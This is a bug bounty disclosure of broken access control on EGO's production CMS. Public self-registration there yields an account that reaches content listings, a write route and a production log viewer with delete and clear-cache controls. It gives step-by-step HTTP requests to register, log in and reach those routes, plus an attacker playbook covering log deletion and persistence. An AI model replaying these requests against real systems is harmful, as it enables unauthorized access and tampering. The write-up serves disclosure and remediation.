---
title: "EGO: Public Registration on Production CMS Admin Panel Leads to Unauthenticated Admin-Level Access, Log Exposure and Content Write Access"
date: 2026-12-20 00:00:00 +0000
categories: [Web, Broken Access Control]
tags: [bugbounty, broken-access-control, access-control, cms, ego, critical, fixed]
---
 
## Target: 

The EGO CMS (cms.ego.co.uk) is the internal platform EGO Power+ (the cordless outdoor power-tool brand, mowers, chainsaws, leaf blowers, hedge trimmers, owned by Chervon, the Chinese manufacturer) uses to manage content for its public storefront.

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20215651.png)

## Background
 
EGO runs a separate production CMS at `cms.ego.co.uk`, built on Laravel 9.37.0 / PHP 8.1.34 / Livewire 2.11.0, used to manage storefront content (blocks, editions, slots, jobs) and to view application logs. The CMS exposes a public `/register` endpoint with no invitation, email verification, or admin approval step, and none of its internal routes enforce a role or permission check once a session exists.

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20221259.png)
 
## Summary
 
Anyone can self-register on `cms.ego.co.uk` and receive an authenticated session that behaves as a de facto administrator. The resulting account can browse internal CMS modules, enumerate hundreds of pages of content, view 43 production `.log` files with download/delete/clear-cache controls in the DOM, and reach the content-write route `/amplience-slots`. No brute force, victim interaction, or prior compromise is required, only network access and a disposable email address.
 
#### Affected Asset
 
- Host: `https://cms.ego.co.uk`
- Application: Ego CMS Laravel 9.37.0 / PHP 8.1.34 / Livewire 2.11.0
- Authentication: Laravel session cookies (`ego_cms_session`) and CSRF
- Sensitive endpoints reachable by a self-registered account:
  - `/dashboard`
  - `/profile`
  - `/amplience-slots` and `POST /amplience-slots`
  - `/cms-blocks` (321 pages)
  - `/editions` (44 pages)
  - `/editions/jobs`
  - `/log-viewer` (43 visible `.log` files)
 

 
## Root Cause
 
The issue is Broken Access Control from a combination of gaps:
 
1. **Public self-registration in production.** `POST /register` creates an active, usable account immediately, no email verification, invitation, or staff approval.
2. **Authentication without authorization.** The self-registered account carries no visible staff/admin role, but no CMS route or controller action checks role or permission. Any authenticated session is treated as fully privileged.
3. **Sensitive modules reachable by any authenticated user.** Content listings, jobs, write forms, and `/log-viewer` have no admin/staff gate.
4. **Write routes missing role/input enforcement.** `/amplience-slots` accepts a `POST` from a self-registered account. An invalid array payload reached the Eloquent insert path before failing, confirming the write flow is reachable even though a valid write wasn't attempted.
5. **Production log viewer exposed.** `/log-viewer` lists 43 production log files with download, `deleteFile`, and `clearCache` controls visible in the DOM. Log entries include internal release paths and stack traces, which raises the risk of secret leakage and makes it easier for an attacker to cover their tracks.
 
 
## Steps to Reproduce
 
**1. Get a CSRF/session cookie**
 
```
GET /sanctum/csrf-cookie HTTP/2
Host: cms.ego.co.uk
Accept: application/json
```
 
Response sets `XSRF-TOKEN` and `ego_cms_session`.


![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20215622.png)

**2. Register a synthetic account**
 
```
POST /register HTTP/2
Host: cms.ego.co.uk
Cookie: XSRF-TOKEN=<cookie>; ego_cms_session=<cookie>
Content-Type: application/json
Accept: application/json
X-XSRF-TOKEN: <XSRF-TOKEN cookie URL-decoded>
 
{
  "name": "Lead CMS Manual",
  "email": "<synthetic>@euploading.com",
  "password": "<synthetic-password>",
  "password_confirmation": "<same-password>"
}
```

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20215633.png)

Observed: `302 Found`, `Location: https://cms.ego.co.uk/dashboard`. The `Set-Cookie` headers in the response carry the session used for every request below.
 
**3. Confirm authenticated access**


```
POST /login HTTP/2
Host: cms.ego.co.uk
Cookie: XSRF-TOKEN=<cookie>; ego_cms_session=<cookie>
Content-Type: application/json
Accept: application/json
X-XSRF-TOKEN: <XSRF-TOKEN cookie URL-decoded>
 
{
  "email": "<synthetic>@euploading.com"
  "password": "<synthetic-password>",
}
```

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20220524.png)

```
GET /dashboard HTTP/2
Host: cms.ego.co.uk
Cookie: XSRF-TOKEN=<new>; ego_cms_session=<new>
Accept: text/html,application/xhtml+xml
```

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20220852.png)

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20221145.png)
 
Observed: `200 OK`, title `Ego CMS`, ~16.5 KB.
 
**4. Walk the internal modules**
 
```
GET /profile                 -> 200
GET /amplience-slots         -> 200, form POST /amplience-slots with slot_id, slot_key, Add
GET /cms-blocks              -> 200, pagination up to page=321
GET /cms-blocks?page=321     -> 200
GET /editions                -> 200, pagination up to page=44
GET /editions?page=44        -> 200
GET /editions/jobs           -> 200
GET /log-viewer              -> 200, 304,072 bytes
```

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20221230.png)

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20221430.png)

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-19%20223212.png)
 
**5. Confirm log exposure**
 
`/log-viewer` lists 43 `.log` files (42 dated app/webhook/rollback-cron files plus `laravel.log`). The DOM contains 43 download links (`/log-viewer/file/<id>/download`), 43 `deleteFile` buttons, and 44 `clearCache` buttons.
 
> Only DOM metadata was inspected: no log content was downloaded or read during testing.
 
**6. Confirm the write route is reachable**
 
Using the `_token` from the `/amplience-slots` form, an intentionally invalid array payload was sent — no content was created:
 
```
POST /amplience-slots HTTP/2
Host: cms.ego.co.uk
Cookie: XSRF-TOKEN=<current>; ego_cms_session=<current>
Content-Type: application/x-www-form-urlencoded
Accept: application/json
X-XSRF-TOKEN: <current XSRF-TOKEN URL-decoded>
Origin: https://cms.ego.co.uk
Referer: https://cms.ego.co.uk/amplience-slots
X-Requested-With: XMLHttpRequest
 
_token=<form-token>&slot_id=test&slot_id=1

```

![Texto alternativo](/assets/img/posts/Screenshot%202026-12-20%20031137.png)

Observed: `200` JSON , not `403`/`419`, the request authenticated and authorized fine; it only failed on the data layer. The production log confirmed the execution path:


**7. Clean up**

```
DELETE /profile HTTP/2
Host: cms.ego.co.uk
Cookie: XSRF-TOKEN=<current>; ego_cms_session=<current>
Content-Type: application/json
Accept: application/json
X-XSRF-TOKEN: <current XSRF-TOKEN URL-decoded>
Origin: https://cms.ego.co.uk
Referer: https://cms.ego.co.uk/profile
 
{"password":"<synthetic-password>"}
```
 
Observed: `302`; a later login attempt with the same credentials returned `422`.


## Complete Flow Summary

1. GET /sanctum/csrf-cookie

It doesn't register or authenticate anyone: it creates an anonymous session and issues the CSRF token that Laravel requires for any POST.

It returns 204 and sets two cookies:

XSRF-TOKEN: encrypted, URL-encoded CSRF token.
Session cookie (ego_cms_session in production): identifies the session; it is HttpOnly.

The CSRF token is tied to that session. That's why sending the token alone isn't enough: you must send both cookies.

2. POST /register

Sent with:

```
Cookie: XSRF-TOKEN=...; ego_cms_session=...
X-XSRF-TOKEN: the URL-decoded value of the XSRF-TOKEN cookie (%3D → =)
Content-Type: application/json
JSON with name, email, password, password_confirmation
```

Laravel validates the CSRF token against the session. If the session is missing or the token is stale/incorrect → 419 Page Expired. If CSRF passes but the data fails validation → 422.

If the registration is valid:

It creates the account with no email verification or approval.
It logs the user in automatically.
It regenerates the session (session()->regenerate()).
It responds with 302 /dashboard and new cookies (Set-Cookie for XSRF-TOKEN and the session cookie).

The cookies from before registration become obsolete.

3. GET /dashboard

Must be made with the new cookies from the 302 and Accept: text/html.

Correct → 200, title Ego CMS.
With old cookies and Accept: text/html → 302 /egogate.
With old cookies and Accept: application/json/XHR → 401 Unauthenticated.

No X-XSRF-TOKEN is needed, and there's no need to call /sanctum/csrf-cookie again for this GET.

4. Login

After registration, login is normally unnecessary, because registration already created the authenticated session. Login is used for a new session or to verify the account:

```
GET /sanctum/csrf-cookie → new cookies and token.
POST /login with those cookies, X-XSRF-TOKEN derived from the decoded cookie, and JSON {email,password}.
302 /dashboard response with new cookies due to session regeneration.
GET /dashboard using those new cookies → 200.
```
 
## Impact
 
**Confidentiality: High**
- Access to internal CMS content and configuration.
- Exposure of 43 production log files, which may contain internal paths, stack traces, tokens, API keys, customer data, or integration details.
 
**Integrity: High**
- Operator-confirmed ability to create, edit, delete, and publish CMS content.
- Opens the door to storefront defacement, fake promotions, malicious redirects, or phishing content.
- Potential stored XSS if CMS blocks accept HTML/JS that the storefront renders unsanitized (not directly tested here).
 
**Availability: High**
- Ability to delete/alter blocks, editions, slots, jobs, logs, or cache could disrupt content delivery and incident response.
- No outage was actually caused during testing; the 10.0 score reflects the confirmed function set and its operational impact if abused.
 
## What an Attacker Could Do
 
1. Register an account publicly and enter the production CMS.
2. Enumerate blocks, editions, slots, jobs, and logs.
3. Modify or delete content, potentially publishing malicious or fraudulent changes.
4. Download production logs looking for secrets, tokens, or PII.
5. Delete logs or clear cache to hide activity or disrupt operations.
6. Create multiple accounts for persistence while registration stays open.
7. Pivot from leaked secrets or content control toward the storefront, Amplience, webhooks, or internal APIs.
 
## Remediation
 
1. Disable public `/register` on `cms.ego.co.uk`; replace it with invitation-only access, SSO, or an allowlist.
2. Invalidate sessions belonging to self-registered or unrecognized accounts.
3. Audit and remove unauthorized CMS accounts created during testing.
4. Enforce role-based authorization on every CMS route and action at the middleware/controller/policy level, including `/dashboard`, `/profile`, `/amplience-slots`, `/cms-blocks`, `/editions`, `/editions/jobs`, and `/log-viewer` with its download/delete/cache actions.
5. Restrict or disable log-viewer download/delete/clear-cache features except for audited, break-glass admin use.
